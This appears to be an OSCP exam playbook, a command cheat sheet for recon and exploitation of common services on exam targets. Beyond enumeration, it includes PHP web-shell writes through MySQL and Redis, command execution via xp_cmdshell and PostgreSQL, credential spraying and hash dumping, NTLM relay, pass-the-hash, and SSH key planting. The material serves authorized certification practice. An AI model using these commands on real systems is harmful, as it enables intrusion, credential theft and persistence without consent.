---
aliases: [Exam Playbook, OSCP recon playbook, Exam Cheatsheet]
tags: [oscp, recon, exam]
---
# Exam Playbook

Open this note at exam start. One file, every command you need. On every target: 15 minutes of recon before searching for exploits.

## 0. Setup

```shell
mkdir -p ~/oscp/{standalone1,standalone2,standalone3,ad}/{recon,loot,exploit}
```

Screenshots and nmap output **while** you work. The report is written from these files, not from memory.

## 1. TCP full port scan

```shell
sudo nmap -sS -p- -n --open -T4 --min-rate 1000 -vv -oA recon/tcp <ip>
sudo nmap -Pn -sS -p- -n --open -T4 --min-rate 1000 -vv -oA recon/tcp <ip>   # host down / AD

ports=$(awk '/^[[:digit:]]/ && /open/{split($1,a,"/"); print a[1]}' recon/tcp.nmap | paste -sd,)
sudo nmap -sS -sC -sV -n -p "$ports" -oA recon/tcp-svc <ip>
```

- Never skip `-p-` (default nmap is top 1000).
- FQDN in output → `/etc/hosts`.
- `-sV` unknown → `nc -nv <ip> <port>`.

## 2. UDP (after TCP)

```shell
sudo nmap -sU -n -T3 -p 53,69,123,137,161,162 --open -oA recon/udp <ip>
```

No `--min-rate` on UDP. `open|filtered` is not open — confirm with the service tool. SNMP 161 is the usual hit.

## 3. For every OPEN port

Log one line per port:

```text
HOST  PORT  SERVICE  VERSION  FINDING  NEXT
```

Useful *findings*: listable share / guest / null session · vhost different from the raw IP · CMS + version · SNMP community `public` · zone transfer · banner with an exact version.

## 4. If 80/443

1. `curl -I` and HTML source / comments
2. `/robots.txt` `/sitemap.xml` `/.git/HEAD` `/favicon.ico`
3. **Virtual hosts** — often *is* the foothold
4. Directory brute with extensions (`php,txt,bak,old,zip`)
5. CMS? → WordPress
6. Only then: web procedure

```shell
curl -s -H "Host: doesnotexist.<domain>" http://<ip> | wc -c
gobuster vhost -u http://<domain> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain -t 50
ffuf -c -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://<domain> -H "Host: FUZZ.<domain>" -fs <size>
ffuf -w wordlist.txt -u http://<ip>/ -H "Host: FUZZ" -ac
```

## 5. If 139/445

Null/guest **always**, even if it "looks like Linux".

```shell
smbclient -N -L //<ip>
smbmap -H <ip>
nxc smb <ip> -u '' -p '' --shares --users
enum4linux-ng <ip> -A -C
```

## 6. Only after that: search for exploits

Version from the banner → `searchsploit` / GitHub. Not the other way around.

## 7. AD set (assumed breach)

Do not treat it like a standalone. You already have creds.

1. `-Pn` on every host in the set
2. Minimum manual enum: users, SPNs, shares
3. BloodHound / BloodHound.py only **after** that

## Skip on the exam

- WHOIS, Shodan, Netcraft, Google dorks
- LLM wordlist generation
- Nessus as a first step (slow, noisy, little signal)
- Searching for exploits before reading banner + shares + vhosts

---

# Services

## FTP — 21

```shell
nmap <ip> -p 21 -sV -sC
ftp <ip>                                  # anonymous, empty password
wget -m --no-passive ftp://anonymous:anonymous@<ip>
hydra -L <user.list> -P <pass.list> ftp://<ip>
```

Inside: `ls`, `cd`, `get`, `put`, `mget`, `mput`, `binary`, `prompt OFF`, `passive`, `bye`.
Writable root + web root → `put shell.php`. TFTP: `tftp <ip>` (UDP 69, no auth).

## SSH — 22

```shell
nmap <ip> -p 22 -sV -sC
hydra -L <user.list> -P <pass.list> -t 4 -f ssh://<ip>
nxc ssh <ip> -u <user.list> -p '<pass>' --continue-on-success

chmod 600 id_rsa && ssh -i id_rsa <user>@<ip>
ssh2john id_rsa > ssh.hash && john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
puttygen key.ppk -O private-openssh -o id_rsa
ssh-keygen -y -f id_rsa                   # public key → find the user in authorized_keys
```

Write access to a home → `authorized_keys`:

```shell
ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519 -N ''
echo '<id_ed25519.pub>' >> /home/<user>/.ssh/authorized_keys
ssh -i ~/.ssh/id_ed25519 -o IdentitiesOnly=yes <user>@<ip>
```

Errors: `UNPROTECTED PRIVATE KEY FILE` → `chmod 600`; `Too many authentication failures` → `-o IdentitiesOnly=yes`; `Permission denied (publickey)` → password auth off, need a key.

## SMTP — 25, 465, 587

```shell
nmap <ip> -p 25,465,587 -sV -sC
nmap <ip> -p 25 --script smtp-open-relay,smtp-commands,smtp-enum-users
smtp-user-enum -M VRFY -u <user> -t <ip>
smtp-user-enum -M RCPT -U <user.list> -t <ip>
swaks --server <ip> --from <attacker@mail.com> --to <user@target.com> --header "Subject: test" --body "Relay-test"
```

Manual relay: `nc -nv <ip> 25` → `EHLO x` `MAIL FROM:` `RCPT TO:` `DATA` `.` `QUIT`.
`VRFY` often disabled or lies; `RCPT TO` is more reliable.

## DNS — 53

```shell
nmap <ip> -p 53 -sV -sC
dig axfr <domain> @<dns-ip>               # zone transfer
host -t AXFR <domain> <dns-ip>
dig any <domain> @<dns-ip>
dig srv _ldap._tcp.dc._msdcs.<domain> @<dns-ip>
dig CH TXT version.bind <dns-ip>
dnsenum --dnsserver <dns-ip> --enum -p 0 -s 0 -f <wordlist> <domain>
dnsrecon -d <domain> -D <wordlist> -t brt
```

New hostnames → `/etc/hosts`, nmap each host, then vhosts.

## POP3 — 110, 995 / IMAP — 143, 993

```shell
nmap <ip> -p 110,995,143,993 -sC -sV
curl -k 'pop3://<ip>' --user <user>:<pass> -v
curl -k 'imaps://<ip>' --user <user>:<pass> -v
nxc pop3 <ip> -u <user.list> -p '<pass>' --continue-on-success
nxc imap <ip> -u <user.list> -p '<pass>' --continue-on-success
```

POP3: `USER` `PASS` `LIST` `RETR <id>` `QUIT`.
IMAP: `1 LOGIN <user> <pass>` `1 LIST "" *` `1 SELECT INBOX` `1 FETCH 1 all` `1 LOGOUT`.
Mailboxes often contain credentials and internal hostnames.

## NFS — 111, 2049

```shell
nmap <ip> -p 111,2049 -sC -sV
showmount -e <ip>
rpcinfo -p <ip>
sudo mount -t nfs <ip>:/<share> ./mnt -o nolock
ls -n ./mnt                               # raw UIDs
sudo umount ./mnt
```

- `no_root_squash` → `cp /bin/bash ./bash && chmod +s ./bash`, then `./bash -p` on the target.
- UID impersonation → `sudo useradd -u <uid> -M temp && sudo su temp`.
- Writable home → `authorized_keys`.

## SMB — 139, 445

```shell
nmap <ip> -p 139,445 -sV -sC
smbclient -N -L //<ip>
smbclient -N //<ip>/<share>
smbmap -H <ip> -r <share>
smbmap -H <ip> --download "<share>\<file>"
nxc smb <ip> -u '' -p '' --shares --users --groups --pass-pol
rpcclient -U "" <ip> -c "enumdomusers"
enum4linux-ng <ip> -A -C
```

Spray / PtH / exec:

```shell
nxc smb <ip> -u <user.list> -p '<pass>' --continue-on-success
nxc smb <ip> -u <user> -H <nthash>
impacket-psexec <domain>/<user>:<pass>@<ip>
impacket-smbexec <domain>/<user>:<pass>@<ip>
impacket-atexec <domain>/<user>:<pass>@<ip> "whoami"
impacket-wmiexec <domain>/<user>:<pass>@<ip>
nxc smb <ip> -u <user> -p <pass> -x "whoami" --exec-method smbexec
nxc smb <ip> -u administrator -p '<pass>' --sam
impacket-secretsdump <domain>/<user>:<pass>@<ip>
```

Responder / relay:

```shell
sudo responder -I <iface> -v
dir \\<your-ip>\share          # on the host you control
hashcat -m 5600 hash.txt rockyou.txt
nxc smb <range> -u '' -p '' --gen-relay-list <targets.txt>
impacket-ntlmrelayx -tf <targets.txt> -smb2support
```

> Start the relay before the trigger. The authentication comes from a host you already control, not from answering name-resolution queries.

## WMI — 135

```shell
nmap <ip> -p 135 -sC -sV
impacket-wmiexec <domain>/<user>:<pass>@<ip>
impacket-wmiexec -hashes :<nthash> <domain>/<user>@<ip>
nxc wmi <ip> -u <user> -p <pass> -x "whoami"
proxychains impacket-wmiexec <user>@<ip>
```

Needs 135 + dynamic RPC. If filtered → WinRM or SMB.

## SNMP — 161, 162 UDP

```shell
sudo nmap -sU --open -p 161 <ip>/<CIDR> -oG open-snmp.txt
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <ip>
snmpwalk -v2c -c public <ip>
snmpwalk -v2c -c private <ip>
snmpwalk -v2c -c <community> -Oa <ip>
braa <community>@<ip>:.1.3.6.*
```

OIDs: `1.3.6.1.2.1.1.1.0` sysDescr · `1.3.6.1.2.1.1.5.0` sysName · `1.3.6.1.2.1.25.4.2.1.2` processes · `1.3.6.1.2.1.25.6.3.1.2` software · `1.3.6.1.4.1.77.1.2.25` Windows users.

## R-Services — 512, 513, 514

```shell
nmap <ip> -p 512,513,514 -sV
rlogin <ip> -l <user>
rsh <ip> -l <user> <command>
rexec <ip> -l <user> -p <pass> <command>
rusers -al <ip>
```

Trusted host (`/etc/hosts.equiv`, `~/.rhosts`) → no password.

## IPMI — 623 UDP

```shell
nmap <ip> -p 623 -sU -sV -sC
msfconsole -q -x "use auxiliary/scanner/ipmi/ipmi_dumphashes; set RHOSTS <ip>; run"
hashcat -m 7300 ipmi.txt -a 3 ?1?1?1?1?1?1?1?1 -1 ?d?u
```

Defaults: Dell iDRAC `root:calvin` · Supermicro `ADMIN:ADMIN`.

## Rsync — 873

```shell
nmap <ip> -p 873 -sV
rsync rsync://<ip>/
rsync -av --list-only rsync://<ip>/<module>
rsync -av rsync://<ip>/<module> ./<local-dir>
rsync -av ./authorized_keys rsync://<ip>/<module>/.ssh/authorized_keys
```

## MSSQL — 1433

```shell
nmap <ip> -p 1433 -sV -sC
nmap <ip> -p 1433 --script ms-sql-empty-password,ms-sql-info,ms-sql-ntlm-info
impacket-mssqlclient <domain>/<user>:<pass>@<ip> -windows-auth
impacket-mssqlclient sa:'<pass>'@<ip>
```

```sql
select @@version;
select name from sys.databases;
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
SELECT name, password_hash FROM sys.sql_logins;
```

## Oracle TNS — 1521

```shell
nmap <ip> -p 1521 -sV --open --script oracle-sid-brute
odat.py all -s <ip>
sqlplus <user>/<pass>@<ip>/<SID>
sqlplus <user>/<pass>@<ip>/<SID> as sysdba
odat.py utlfile -s <ip> -d <SID> -U <user> -P <pass> --sysdba --putFile <webroot> <out> ./<payload>
```

```sql
select name, password from sys.user$;
```

## MySQL — 3306

```shell
nmap <ip> -p 3306 -sV -sC
mysql -u <user> -p<pass> -h <ip>
mysql -u root -h <ip>
nxc mysql <ip> -u <user.list> -p '<pass>' --continue-on-success
```

```sql
select version();
show databases;
select user, authentication_string from mysql.user;
select load_file('/etc/passwd');
select '<?php system($_GET["c"]); ?>' into outfile '/var/www/html/shell.php';
select @@secure_file_priv;
```

## RDP — 3389

```shell
nmap <ip> -p 3389 -sV -sC
nxc rdp <ip> -u <user.list> -p '<pass>' --continue-on-success
xfreerdp /v:<ip> /u:<user> /p:'<pass>' /d:<domain> /cert:ignore
xfreerdp /v:<ip> /u:<user> /pth:<nthash> /cert:ignore      # Restricted Admin
xfreerdp /v:<ip> /u:<user> /p:'<pass>' /drive:share,/tmp/share /cert:ignore
```

Session hijack (as SYSTEM): `query user` → `tscon <victim-id> /dest:<your-id>`.

## PostgreSQL — 5432

```shell
nmap <ip> -p 5432 -sV -sC
psql -h <ip> -U postgres -d postgres
hydra -l <user> -P <pass.list> <ip> postgres
```

```sql
\l
\du
SELECT usename, passwd FROM pg_shadow;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
```

## WinRM — 5985, 5986

```shell
nmap <ip> -p 5985,5986 -sV -sC
nxc winrm <ip> -u <user.list> -p '<pass>' --continue-on-success
evil-winrm -i <ip> -u <user> -p <pass>
evil-winrm -i <ip> -u <user> -H <nthash>
evil-winrm -i <ip> -u <user> -p <pass> -S
```

## Redis — 6379

```shell
nmap <ip> -p 6379 -sV
redis-cli -h <ip>
```

```text
INFO
CONFIG GET *
KEYS *
GET <key>
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET x "<?php system($_GET['c']); ?>"
SAVE
MODULE LOAD /path/exp.so
```

---

# From Windows

```cmd
net view \\<host> /all
net view /domain:<domain>
net use \\<host>\<share> /user:<domain>\<user> <password>
net user /domain
net group "Domain Admins" /domain
net localgroup administrators
net accounts /domain
dir \\<host>\<share>
copy \\<host>\<share>\<file> .
```

```powershell
Test-NetConnection -ComputerName <host> -Port 445
Get-SmbShare
Get-SmbServerConfiguration | Select EnableSMB1Protocol, RequireSecuritySignature
Invoke-Command -ComputerName <host> -ScriptBlock { whoami } -Credential $cred
wmic /node:<host> process call create "cmd.exe /c whoami"
```

---

# Scope

In scope: everything above, on hosts in scope.

Prohibited on OSCP+: active network attacks (ARP spoofing, MITM), DoS, attacks on out-of-scope hosts. Passive capture from a pivot you already control is fine.
